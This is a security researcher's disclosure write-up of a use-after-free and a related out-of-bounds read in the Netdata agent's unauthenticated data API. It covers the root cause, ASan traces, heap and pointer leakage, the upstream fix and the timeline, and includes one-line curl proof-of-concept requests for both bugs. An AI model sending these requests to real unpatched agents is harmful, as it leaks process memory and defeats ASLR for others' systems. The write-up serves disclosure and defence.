## In short

Netdata is an open-source monitoring agent that runs on millions of machines. By default it exposes a web server on port 19999. While auditing its query engine, I found a use-after-free that a single unauthenticated GET request to `/api/v2/data` (or `/api/v3/data`) is enough to trigger.

The mechanism fits in one sentence. The `cardinality_limit` reduction frees the original query result, including the `STRING` objects that hold the grouped dimension names, and the JSON formatter for detailed output (`options=details`) then reads one of those freed `STRING`s. On a normal build, the result is heap memory leaking to the client, raw pointers included. Under a hardened allocator or a sanitizer, the agent crashes.

VulnCheck scored it 6.9 (MEDIUM, CVSS 4.0). I reported it through coordinated disclosure via a GitHub Security Advisory, and it is now tracked as CVE-2026-146587. The [CVE summary](/publications/cve-2026-146587) has the official data.

## A data API open to everyone

On a default install, the agent does not enable bearer token protection. The data endpoints (`/api/v1/data`, `/api/v2/data`, `/api/v3/data`, `weights`, `contexts`, and so on) only require the `HTTP_ACCESS_ANONYMOUS_DATA` access level, which any unauthenticated client gets. If you can reach the web port (TCP 19999 by default), you can query these endpoints.

Everything that follows is therefore remote and needs no authentication at all.

> I didn't find this bug by reading code. I found it by fuzzing an agent built with `-DENABLE_ADDRESS_SANITIZER=On`, using requests biased toward combinations of `group_by` + `cardinality_limit` + `options=details`. A release build doesn't crash, because the memory arena absorbs the access. Without the sanitizer, I would have missed it.

![Drake meme. No: reading Netdata's query engine line by line. Yes: letting ASan do the reading while I sleep.](/images/articles/netdata/meme-drake.en.webp)
*My methodology, honestly summarised.*

## What cardinality_limit does

A Netdata query result lives in an `RRDR` structure (round-robin database result): a set of dimensions, each with its value arrays and metadata (names, options, units…). When the query uses a `group_by`, each result dimension gets a grouped name, stored in a `STRING` object, which is an interned, reference-counted string.

`cardinality_limit` caps the number of dimensions returned. When the result has more than that, `rrd2rrdr_cardinality_limit()` builds a new, reduced `RRDR` and frees the original:

```c
// src/web/api/queries/query-cardinality-limit.c:390
    // Free the original RRDR
    rrdr_free(owa, r);
    return new_r;
```

And `rrdr_free()` does free the dimension names of that original `RRDR`:

```c
// src/web/api/queries/rrdr.c:66
    string_freez(r->di[d]);
    string_freez(r->dn[d]);   // the grouped dimension name STRING is freed here
    string_freez(r->du[d]);
```

## The root cause: a pointer that outlives its string

During the `group_by`, that same `STRING` object was also stored in the per-metric state of the shared `QUERY_TARGET`:

```c
// src/web/api/queries/query-group-by-init.c:476
    qm->grouped_as.name = entries[pos].name;
```

Nothing updates that pointer or takes a new reference when the original `RRDR` is freed. The `QUERY_TARGET`, meanwhile, outlives the reduction. From then on, `qm->grouped_as.name` points to a freed `STRING`.

All it takes next is for the client to ask for detailed output (`options=details`): the v2 formatter that builds the detailed objects tree dereferences that pointer.

```c
// src/web/api/formatters/jsonwrap-objects-tree.c:156
    buffer_json_member_add_string(wb, "as", string2str(qm->grouped_as.name));  // use-after-free
```

Put together, it comes down to three steps:

```text
group_by            ->  qm->grouped_as.name = STRING "grouped_name"
cardinality_limit   ->  rrdr_free(r)  =>  string_freez(grouped_name)   [FREED]
options=details     ->  string2str(qm->grouped_as.name)                [USE-AFTER-FREE]
```

There is no parsing error and no bounds overflow here. As far as the type system is concerned, the pointer is perfectly valid; it's the memory behind it that went back to the allocator in the meantime. To spot this kind of bug by reading code, you have to follow an object's lifetime across two subsystems (reduction and formatting), and a quick read won't get you there.

![Gru's plan meme. Group the dimensions; fold them with cardinality_limit; read their names back for options=details; and Gru realising, in front of the same step again.](/images/articles/netdata/meme-gru.en.webp)
*The plan was perfect until step three.*

## One request, one ASan crash

A single unauthenticated GET request is enough. There's no need to name a context: without `contexts=`, the query covers every context, which produces enough grouped dimensions to go over the limit.

```bash
curl -s 'http://TARGET:19999/api/v2/data?after=-1&aggregation=count&options=unaligned,details,objectrows&time_group_options=0x7fffffff&group_by_label=ratio&cardinality_limit=5'
```

On an agent built with AddressSanitizer, the request aborts immediately (reproduced 3 out of 3 times). The trace, abridged:

```text
==ERROR: AddressSanitizer: heap-use-after-free READ of size 1
  #0 buffer_json_strcat                  src/libnetdata/buffer/buffer.h:307
  #3 query_target_detailed_objects_tree  src/web/api/formatters/jsonwrap-objects-tree.c:156
  #4 rrdr_json_wrapper_begin2            src/web/api/formatters/jsonwrap-v2.c:540
  #7 api_v23_data_internal               src/web/api/v2/api_v2_data.c:246

freed by thread T... here:
  #3 string_freez                        src/libnetdata/string/string.c:389
  #4 rrdr_free                           src/web/api/queries/rrdr.c:66
  #5 rrd2rrdr_cardinality_limit          src/web/api/queries/query-cardinality-limit.c:390
```

Each parameter has a job. `cardinality_limit=5` triggers the reduction, and with it the free. `options=details` makes the agent emit the objects tree that reads `grouped_as.name`. `group_by_label=ratio` and `aggregation=count` produce the grouped dimensions. The same request works identically on `/api/v3/data`.

![This is fine meme: the dog sitting in a burning room. Caption: the release build, right after cardinality_limit=5.](/images/articles/netdata/meme-fine.en.webp)
*No crash does not mean no bug.*

## On the official image: a leaking heap

A sanitizer crash is satisfying, but what I really cared about was how the official `netdata/netdata:stable` image behaves. And there, memory leaks. Since `options=details` emits `grouped_as.name` for every metric, the freed block gets reallocated, then copied as is by `buffer_json_strcat` into the `"as"` fields of the JSON response.

To be sure, I compared the same request with and without `cardinality_limit` (5 out of 5 runs):

```text
...&format=json2                       ->  0 non-printable bytes
...&format=json2&cardinality_limit=5   ->  ~1700 to 5000 bytes (heap memory)
```

The leaked bytes land in the `"as"` fields, and they contain two kinds of things.

First, pieces of neighbouring strings on the heap, picked up from the freed block: identifiers internal to the process that appear nowhere in the request, such as `/proc/...` paths, systemd service names or internal metric names from the plugin framework. This really is daemon memory, not an echo of what I sent.

Second, live pointers. The agent only escapes `"`, `\\` and control characters below `0x20`, so pointer bytes go through untouched. I rebuilt the little-endian addresses from one response and checked them against `/proc/<pid>/maps` on an equivalent build: all 31 out of 31 candidates fall inside mapped regions, both `[heap]` and `libc.so.6`. An unauthenticated client gets everything it needs to defeat ASLR completely.

![Panik, Kalm, Panik meme. Panik: the JSON response has non-printable bytes in it. Kalm: it's just bits of heap strings. Panik: there are also pointers into [heap] and libc.](/images/articles/netdata/meme-panik.en.webp)
*My state of mind while analysing the leak.*

Denial of service is secondary. Under a hardened allocator (with guard pages) or on a sanitizer build, the dangling read takes the agent down. On a stock container, the crash depends on heap state and isn't reliable, while the leak happens on every vulnerable request. That is also why VulnCheck rated confidentiality as Low (6.9). For my part, I had suggested a High confidentiality impact.

## The sibling bug: an out-of-bounds read on API v1

The same root cause produces a second bug on the v1 path. Some formatters iterate over `qt->query.used`, the original number of dimensions, instead of the reduced count of the `RRDR`. But the reduced `RRDR` has an options array `od[]` of size `cardinality_limit`, and `jsonwrap-v1.c` walks it up to the original count. The result is an out-of-bounds read (CWE-125):

```bash
curl -s 'http://TARGET:19999/api/v1/data?chart=system.cpu&cardinality_limit=1&options=jsonwrap'
```

```text
==ERROR: AddressSanitizer: heap-buffer-overflow READ of size 1
  #0 query_target_metrics_latest_values  src/web/api/formatters/jsonwrap-v1.c:64
  #4 api_v1_data                          src/web/api/v1/api_v1_data.c:178
allocated by: onewayalloc_mallocz -> rrdr_create (rrdr.c:144)
              -> rrd2rrdr_cardinality_limit (query-cardinality-limit.c:110)
```

The class is different (CWE-125 rather than CWE-416), and so is the endpoint (v1 rather than v2/v3), but the root cause and the fix are the same. So I reported it as a related variant in the same advisory, not as a separate CVE.

![Two buttons meme. Button one: iterate over r->d. Button two: iterate over qt->query.used. The sweating man: jsonwrap-v1.c.](/images/articles/netdata/meme-buttons.en.webp)
*It picked the wrong button.*

## The fix

The underlying problem is that the formatters read dimension metadata through the shared `QUERY_TARGET`, even though the reduction may have freed the original `RRDR` in the meantime. In my report, I suggested three options:

1. iterate over the actual dimension count of the current `RRDR` (`r->d`) rather than `qt->query.used`, which closes both the v2/v3 UAF and the v1 out-of-bounds read;
2. duplicate (`string_dup()`) the grouped dimension names into the reduced `RRDR` or the `QUERY_TARGET`, so that ownership survives `rrdr_free()`;
3. defer `rrdr_free()` until after the response has been formatted.

The Netdata team fixed the issue in [PR #24897](https://github.com/netdata/netdata/pull/24897), merged on 23 November 2026 ([commit 4c26962](https://github.com/netdata/netdata/commit/4c269621f489d6ab398988c4f73efb856ac3e473)). Grouped metrics no longer keep borrowed pointers to the dimension's name, id and units, only its index in the result. The reduction remaps that index, and the `"as"` field is read from the result actually being formatted. In the PR's tests, the ASan build that aborted 3 out of 3 times now responds normally 3 out of 3 times.

What this bug really raises is a question of ownership. As soon as an object travels between several subsystems (here the query, its reduction and its formatting), you need to be able to say who owns its memory, and until when. Here, the reduction believed it owned the `STRING`s and freed them, while the formatter believed it could still read them.

![Distracted boyfriend meme. The JSON formatter turns to look at an already freed STRING, while the reduced RRDR stares at him.](/images/articles/netdata/meme-boyfriend.en.webp)
*The whole bug, in one picture.*

## Disclosure

I followed Netdata's process: a private GitHub Security Advisory rather than a public issue, with a minimal PoC, the ASan trace and the affected versions. A single advisory covers the UAF, which is the main finding, and its out-of-bounds read variant on API v1.

- **23 November 2026**: fix merged into Netdata ([PR #24897](https://github.com/netdata/netdata/pull/24897)).
- **7 December 2026**: VulnCheck advisory and CVE-2026-146587 published.

| Field | Value |
| --- | --- |
| Target | Netdata Agent (FOSS), versions ≤ 2.13.0 |
| Class | CWE-416 (use-after-free), leading to CWE-200 (information exposure) |
| Vector | `CVSS:4.0/AV:N/AC:L/AT:N/PR:N/UI:N/VC:L/VI:N/VA:L/SC:N/SI:N/SA:N` |
| Score | 6.9 (MEDIUM) |
| CVE | CVE-2026-146587 |
| Advisory | [VulnCheck](https://www.vulncheck.com/advisories/netdata-through-2.13.0-use-after-free-via-data-api-cardinality-limit) |

## What I take away

Two things, mostly. For lifetime bugs, a sanitizer-backed fuzzer, pointed at a recent and still lightly tested feature, did far more for me than reading code. And an impact that looks modest at first, a one-byte read on a freed object, can turn into a pointer leak and a full ASLR bypass handed to any remote client, depending on the path it takes on the way out.
